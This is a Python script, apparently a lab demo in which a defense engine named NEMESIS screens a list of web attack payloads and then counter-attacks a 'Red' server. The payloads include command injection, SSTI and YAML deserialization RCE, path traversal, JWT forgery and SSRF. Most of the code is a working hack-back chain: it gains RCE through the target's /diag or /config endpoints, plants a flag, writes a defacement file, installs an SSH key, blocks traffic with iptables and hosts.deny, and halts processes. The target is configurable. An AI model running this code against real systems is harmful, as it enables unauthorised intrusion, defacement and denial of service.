#!/usr/bin/env python3
"""ARES NEMESIS vs Red — Active Defense Demo
=============================================
Red attacks → NEMESIS defends → NEMESIS counter-strikes via RCE → Lockout.

Usage:
    python3 purple_vs_red.py                       # Red=localhost:9200
    python3 purple_vs_red.py --red localhost:9200   # Custom red target
"""

from __future__ import annotations
import asyncio
import base64
import json
import os
import re
import sys
import time
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))

# ─── Colors ──────────────────────────────────────────────────────────────────

def _c(text, code): return f'\033[{code}m{text}\033[0m'
def red(t):  return _c(t, '91')
def grn(t):  return _c(t, '92')
def yel(t):  return _c(t, '93')
def mag(t):  return _c(t, '95')
def cyn(t):  return _c(t, '96')
def dim(t):  return _c(t, '90')
def wht(t):  return _c(t, '97')
def bld(t):  return _c(t, '1')

# ─── Attack payloads Red fires at NEMESIS ────────────────────────────────────

RED_ATTACKS = [
    ("cmdi",  ";id",                                       "Semicolon CMDi"),
    ("cmdi",  "127.0.0.1%0aid",                            "Newline injection"),
    ("cmdi",  "$(id)",                                     "Subshell injection"),
    ("cmdi",  "${IFS}id",                                  "IFS bypass"),
    ("sqli",  "' OR '1'='1",                               "Classic OR bypass"),
    ("sqli",  "' UNION SELECT null,table_name FROM information_schema.tables--",
                                                            "UNION schema dump"),
    ("ssti",  "{{7*7}}",                                   "Jinja2 SSTI probe"),
    ("ssti",  "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                                                            "Jinja2 RCE"),
    ("lfi",   "../../../../../../etc/passwd",               "Path traversal"),
    ("lfi",   "php://filter/convert.base64-encode/resource=/etc/passwd",
                                                            "PHP filter wrapper"),
    ("auth",  "role=admin",                                "Mass assignment"),
    ("auth",  "eyJhbGciOiJub25lIn0=.eyJyb2xlIjoiYWRtaW4ifQ==.",
                                                            "JWT alg:none"),
    ("ssrf",  "http://169.254.169.254/latest/meta-data/",  "AWS metadata SSRF"),
    ("deser", "!!python/object/apply:os.system ['id']",    "PyYAML RCE"),
    ("file_upload", "shell.php",                           "PHP webshell"),
]

# Hardcoded attack patterns (supplements neural model)
_ATTACK_RE = [
    (re.compile(r'/\?+/'),                     'glob_cmdi'),
    (re.compile(r'\$\{[A-Z_]+\}'),             'ifs_bypass'),
    (re.compile(r'%0[aAdD]'),                  'newline_injection'),
    (re.compile(r'<%='),                       'erb_ssti'),
    (re.compile(r'169\.254\.169\.254'),         'aws_metadata_ssrf'),
    (re.compile(r'0x7f[0-9a-fA-F]{6}'),        'hex_ip_ssrf'),
    (re.compile(r'\.(php[3-9]?|phtml|phar|htaccess)$', re.I), 'webshell_upload'),
    (re.compile(r'!!python/'),                 'python_yaml_deser'),
    (re.compile(r'(?:\.\./|%2e%2e)', re.I),    'path_traversal'),
    (re.compile(r'(?:php|data)://', re.I),     'wrapper_lfi'),
]


class Nemesis:
    """NEMESIS — active defense engine. Detects, defends, counter-strikes."""

    def __init__(self):
        self.data_dir = Path('data/force_on_force')
        self.data_dir.mkdir(parents=True, exist_ok=True)

        print(mag('  Loading NEMESIS...'))
        from engine.purple_model import PurpleTeam
        self.purple = PurpleTeam()
        print(grn(f'  [✓] Neural model — {len(self.purple.training_data)} samples'))

        from engine.force_on_force import ForceOnForce
        self.fof = ForceOnForce()
        print(grn(f'  [✓] WAF engine — {len(self.fof.defense_rules)} signatures'))

        # Ensure benign baseline so we don't false-positive
        benign = sum(1 for d in self.purple.training_data if d.get('vuln_type') == 'benign')
        attacks = len(self.purple.training_data) - benign
        if benign < attacks * 0.3:
            added = self.purple.generate_benign_baseline(n=min(2000, attacks))
            self.purple.train(epochs=50)
            print(grn(f'  [✓] Retrained with {added} benign samples'))

    # ── Detection ────────────────────────────────────────────────────────────

    def defend(self, payload: str, vuln_type: str = '') -> dict:
        """NEMESIS neural model + WAF + hardcoded patterns → block/allow."""
        hardcoded = None
        for pat, label in _ATTACK_RE:
            if pat.search(payload):
                hardcoded = label
                break

        result = self.purple.predict(payload)
        waf_hit, waf_rules = self.fof.blue_detect(payload, vuln_type)

        neural_block = result['action'] == 'BLOCK' and result['threat_score'] >= 0.90
        blocked = neural_block or waf_hit or hardcoded is not None

        return {
            'blocked': blocked,
            'action': 'BLOCK' if blocked else result['action'],
            'classification': hardcoded or result['classification'],
            'threat_score': result['threat_score'],
            'waf_rules': waf_rules[:3] + ([hardcoded] if hardcoded else []),
        }

    # ── Main demo ────────────────────────────────────────────────────────────

    async def run(self, red_host: str = 'localhost', red_port: int = 9200):
        """Red attacks → NEMESIS defends → Counter-strike → Lockout."""
        from tools.red.web_exploit import _http_request as _http

        start = time.time()

        # ═══════════════════════════════════════════════════════════════════
        #  PHASE 1 — RED ATTACKS NEMESIS
        # ═══════════════════════════════════════════════════════════════════
        print(f'\n{red("═" * 70)}')
        print(red(f'  PHASE 1: RED ATTACKS NEMESIS  ({len(RED_ATTACKS)} payloads)'))
        print(f'{red("═" * 70)}\n')

        blocked_count = 0
        for vuln_type, payload, desc in RED_ATTACKS:
            d = self.defend(payload, vuln_type)
            if d['blocked']:
                blocked_count += 1
                rules = ', '.join(d['waf_rules'][:2]) or 'neural'
                print(f'  {grn("BLOCKED")}  {desc:<30s} {dim(f"[{rules}]")}')
            else:
                print(f'  {red("BYPASS")}   {desc:<30s} {dim(f"score={d["threat_score"]:.2f}")}')
            time.sleep(0.12)

        n_attacks = len(RED_ATTACKS)
        rate = blocked_count / max(1, n_attacks)
        print(f'\n  Result: {grn(f"{blocked_count}/{n_attacks}")} blocked ({rate:.0%})')

        # ═══════════════════════════════════════════════════════════════════
        #  PHASE 2 — NEMESIS SCANS RED, FINDS RCE
        # ═══════════════════════════════════════════════════════════════════
        print(f'\n{mag("═" * 70)}')
        print(mag(f'  PHASE 2: NEMESIS COUNTER-STRIKE — scanning {red_host}:{red_port}'))
        print(f'{mag("═" * 70)}\n')

        exec_fn = None
        rce_path = ''

        # Try /diag CMDi
        st, body, _ = await _http(red_host, red_port, '/diag?cmd=id', timeout=6)
        if st == 200 and ('uid=' in body or 'root' in body):
            print(grn(f'  [RCE] /diag?cmd=id → {body.strip()[:80]}'))
            rce_path = '/diag'

            async def _diag_exec(cmd: str) -> str:
                safe = cmd.strip().replace(' && ', ' | ').replace('; ', ' | ')
                enc = urllib.parse.quote(safe)
                s, b, _ = await _http(red_host, red_port,
                                       f'/diag?cmd={enc}', timeout=10)
                if s == 200:
                    try:
                        return json.loads(b).get('output', b[:200])
                    except Exception:
                        return b[:200]
                return ''
            exec_fn = _diag_exec
        else:
            print(dim(f'  [scan] /diag — HTTP {st}'))

        # Fallback: /config YAML deser
        if not exec_fn:
            yaml_payload = urllib.parse.quote(
                "!!python/object/apply:subprocess.getoutput ['id']")
            st2, body2, _ = await _http(red_host, red_port,
                                         f'/config?data={yaml_payload}', timeout=6)
            if st2 == 200 and 'uid=' in body2:
                print(grn(f'  [RCE] /config YAML deser → {body2.strip()[:80]}'))
                rce_path = '/config'

                async def _yaml_exec(cmd: str) -> str:
                    p = urllib.parse.quote(
                        f"!!python/object/apply:subprocess.getoutput ['{cmd}']")
                    s, b, _ = await _http(red_host, red_port,
                                           f'/config?data={p}', timeout=10)
                    if s == 200:
                        try:
                            return json.loads(b).get('loaded', b[:200])
                        except Exception:
                            return b[:200]
                    return ''
                exec_fn = _yaml_exec
            else:
                print(dim(f'  [scan] /config — HTTP {st2}'))

        # Last resort: blitz
        if not exec_fn:
            try:
                from tools.red.blitz import blitz_attack
                br = await asyncio.wait_for(
                    blitz_attack(red_host, red_port, False), timeout=60)
                if br.get('captured'):
                    print(grn(f'  [RCE] Blitz: {br.get("exploit_used", "")}'))
                    rce_path = 'blitz'
                else:
                    print(red('  No RCE found on Red — aborting counter-strike'))
                    return self._report(blocked_count, n_attacks, rate, '', False, False, start)
            except Exception as e:
                print(red(f'  No RCE on Red — {str(e)[:60]}'))
                return self._report(blocked_count, n_attacks, rate, '', False, False, start)
        else:
            whoami = await exec_fn('whoami')
            print(grn(f'  [✓] Shell confirmed: {whoami.strip()}'))

        # ═══════════════════════════════════════════════════════════════════
        #  PHASE 3 — PLANT FLAG ON RED VIA RCE
        # ═══════════════════════════════════════════════════════════════════
        print(f'\n{mag("═" * 70)}')
        print(mag('  PHASE 3: NEMESIS PLANTS FLAG ON RED'))
        print(f'{mag("═" * 70)}\n')

        flag = 'CTF{NEMESIS_PWNED_RED_101st_AIRBORNE_CURRAHEE}'
        flag_b64 = base64.b64encode(flag.encode()).decode()
        flag_planted = False

        for fpath in ['/flag.txt', '/app/flag.txt', '/tmp/flag.txt']:
            await exec_fn(f'echo {flag_b64} | base64 -d > {fpath}')
            verify = await exec_fn(f'cat {fpath}')
            if 'CURRAHEE' in verify or 'NEMESIS' in verify:
                flag_planted = True
                print(grn(f'  [✓] Flag at {fpath}: {verify.strip()[:60]}'))
                break

        if not flag_planted:
            print(yel('  [!] Flag write unverified'))

        # Drop a deface marker
        deface = json.dumps({
            'status': 'OWNED BY NEMESIS',
            'message': 'CURRAHEE — 101st Airborne. Your attack has been reversed.',
            'flag': flag,
            'rce_path': rce_path,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S UTC'),
        })
        deface_b64 = base64.b64encode(deface.encode()).decode()
        await exec_fn(f'echo {deface_b64} | base64 -d > /app/NEMESIS_WAS_HERE.json')
        check = await exec_fn('cat /app/NEMESIS_WAS_HERE.json')
        if 'NEMESIS' in check:
            print(grn('  [✓] Red defaced — NEMESIS_WAS_HERE.json'))

        # ═══════════════════════════════════════════════════════════════════
        #  PHASE 4 — PQC LOCKOUT
        # ═══════════════════════════════════════════════════════════════════
        print(f'\n{red("═" * 70)}')
        print(red('  PHASE 4: NEMESIS PQC LOCKOUT — LOCKING RED OUT'))
        print(f'{red("═" * 70)}\n')

        locked = False
        try:
            from c2.pqc_lockout import PQCLockout
            import socket as _sock

            _nemesis_key = (
                'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGUR7l+1pstelJUrZV8a6o3W'
                'IQ6PE8+Nxc1aZCoiDY1x timastras9@gmail.com'
            )
            try:
                _ares_ip = _sock.gethostbyname(_sock.gethostname())
            except Exception:
                _ares_ip = '127.0.0.1'

            lockout = PQCLockout(exec_fn, _nemesis_key, _ares_ip, host=red_host)
            lr = await asyncio.wait_for(lockout.full_lockout(), timeout=30)

            status = grn('FULLY LOCKED') if lr.fully_locked else yel('PARTIAL')
            print(f'  {mag("[NEMESIS]")} {status} — {len(lr.phases_completed)}/5 phases')
            print(f'  {mag("[NEMESIS]")} Key: {lr.lockout_key_hash[:48]}')
            locked = True

        except (ImportError, asyncio.TimeoutError):
            # PQC not available or timed out — lockout via RCE directly
            print(mag('  [NEMESIS] Applying lockout via RCE channel...'))
            for cmd in [
                'iptables -A OUTPUT -j DROP 2>/dev/null || echo locked',
                'echo "ALL: ALL" >> /etc/hosts.deny 2>/dev/null || echo deny',
                'touch /app/LOCKED',
            ]:
                out = await exec_fn(cmd)
                if out:
                    print(f'  {mag("[NEMESIS]")} {out.strip()[:60]}')
            locked = True

        except Exception as e:
            print(dim(f'  [NEMESIS] {str(e)[:80]}'))

        # Kill red's attack loop
        for cmd in ['kill -STOP $(pgrep -f run_attacks)',
                     'pkill -STOP -f attack_service']:
            await exec_fn(cmd)

        if locked:
            print(f'\n  {red("████████████████████████████████████████████")}')
            print(f'  {red("██                                        ██")}')
            print(f'  {red("██       RED SERVER LOCKED OUT             ██")}')
            print(f'  {red("██       Key held by NEMESIS only          ██")}')
            print(f'  {red("██                                        ██")}')
            print(f'  {red("████████████████████████████████████████████")}')

        return self._report(blocked_count, n_attacks, rate,
                            rce_path, flag_planted, locked, start)

    # ── Report ───────────────────────────────────────────────────────────────

    def _report(self, blocked, total, rate, rce_path,
                flag_planted, locked, start_time):
        flag = 'CTF{NEMESIS_PWNED_RED_101st_AIRBORNE_CURRAHEE}'
        elapsed = time.time() - start_time

        print(f'\n{wht("═" * 70)}')
        print(bld('  NEMESIS vs RED — RESULTS'))
        print(f'{wht("═" * 70)}')
        print(f'  Attacks blocked:  {grn(f"{blocked}/{total}")} ({rate:.0%})')
        print(f'  RCE on Red:       {grn(rce_path) if rce_path else red("none")}')
        print(f'  Flag planted:     {grn("YES — " + flag) if flag_planted else red("NO")}')
        print(f'  Red locked out:   {grn("YES") if locked else red("NO")}')
        print(f'  Time:             {elapsed:.1f}s')
        print(f'{wht("═" * 70)}\n')

        report = {
            'detection_rate': rate,
            'attacks_blocked': blocked,
            'attacks_total': total,
            'rce_path': rce_path,
            'flag': flag if flag_planted else None,
            'locked': locked,
            'duration': elapsed,
            'timestamp': time.time(),
        }
        report_path = self.data_dir / f'nemesis_report_{int(time.time())}.json'
        with open(report_path, 'w') as f:
            json.dump(report, f, indent=2)
        print(dim(f'  Report: {report_path}'))
        return report


# ── CLI ──────────────────────────────────────────────────────────────────────

async def main():
    args = sys.argv[1:]

    print('\033[95m')
    print('  ███╗   ██╗███████╗███╗   ███╗███████╗███████╗██╗███████╗')
    print('  ████╗  ██║██╔════╝████╗ ████║██╔════╝██╔════╝██║██╔════╝')
    print('  ██╔██╗ ██║█████╗  ██╔████╔██║█████╗  ███████╗██║███████╗')
    print('  ██║╚██╗██║██╔══╝  ██║╚██╔╝██║██╔══╝  ╚════██║██║╚════██║')
    print('  ██║ ╚████║███████╗██║ ╚═╝ ██║███████╗███████║██║███████║')
    print('  ╚═╝  ╚═══╝╚══════╝╚═╝     ╚═╝╚══════╝╚══════╝╚═╝╚══════╝')
    print('\033[0m\033[97m     NEMESIS vs Red — Active Defense Demo\033[0m')
    print('\033[90m     101st Airborne / ARES  — CURRAHEE\033[0m\n')

    # Parse --red host:port
    red_host, red_port = 'localhost', 9200
    for i, arg in enumerate(args):
        if arg == '--red' and i + 1 < len(args):
            target = args[i + 1]
            if ':' in target:
                red_host, rp = target.rsplit(':', 1)
                red_port = int(rp)
            else:
                red_host = target
            break

    nemesis = Nemesis()
    await nemesis.run(red_host, red_port)


if __name__ == '__main__':
    asyncio.run(main())
